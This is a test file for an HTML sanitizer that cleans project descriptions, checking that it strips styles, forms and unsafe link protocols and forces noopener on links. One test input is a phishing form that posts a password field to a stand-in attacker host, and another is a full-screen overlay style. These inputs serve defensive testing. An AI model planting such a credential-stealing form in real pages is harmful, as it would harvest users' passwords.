// @vitest-environment jsdom
// happy-dom breaks DOMPurify (empty nodeName via Node.prototype)
import {afterEach, describe, it, expect} from 'vitest'
import {sanitizeProjectDescription} from './sanitizeProjectDescription'

afterEach(() => {
	delete window.ADDITIONAL_LINK_PROTOCOLS
})

describe('sanitizeProjectDescription', () => {
	it('drops style attributes', () => {
		const html = sanitizeProjectDescription('<p style="position:fixed;inset:0">x</p>')

		expect(html).toBe('<p>x</p>')
	})

	it('drops style tags', () => {
		const html = sanitizeProjectDescription('<p>x</p><style>body{background:red}</style>')

		expect(html).toBe('<p>x</p>')
	})

	it('drops form elements', () => {
		const html = sanitizeProjectDescription(
			'<form action="//attacker.example/steal" method="post"><input name="password" type="password"><select><option>a</option></select><textarea>b</textarea><button>Confirm</button></form>',
		)

		expect(html).not.toMatch(/<(form|input|button|select|textarea)/)
		expect(html).not.toContain('attacker.example')
	})

	it('forces noopener on links with a target', () => {
		const html = sanitizeProjectDescription('<a href="https://example.com" target="_blank" rel="opener">x</a>')

		expect(html).toBe('<a href="https://example.com" target="_blank" rel="noopener noreferrer">x</a>')
	})

	it('keeps configured protocols on links', () => {
		window.ADDITIONAL_LINK_PROTOCOLS = ['Codex']
		const html = sanitizeProjectDescription('<a href="codex://threads/123" target="_blank">Thread</a>')

		expect(html).toBe('<a href="codex://threads/123" target="_blank" rel="noopener noreferrer">Thread</a>')
	})

	it('requires opt-in and keeps other URL sanitization rules', () => {
		window.ADDITIONAL_LINK_PROTOCOLS = ['codex', 'data']
		const html = sanitizeProjectDescription(
			'<a href="vscode://example">Unconfigured</a><a href="data:text/plain,hello">Data</a><img src="codex://threads/123">',
		)

		expect(html).toBe('<a>Unconfigured</a><a>Data</a><img>')
	})

	it('keeps regular formatting', () => {
		const html = sanitizeProjectDescription('<p><strong>a</strong> <em>b</em></p><ul><li>c</li></ul>')

		expect(html).toBe('<p><strong>a</strong> <em>b</em></p><ul><li>c</li></ul>')
	})
})
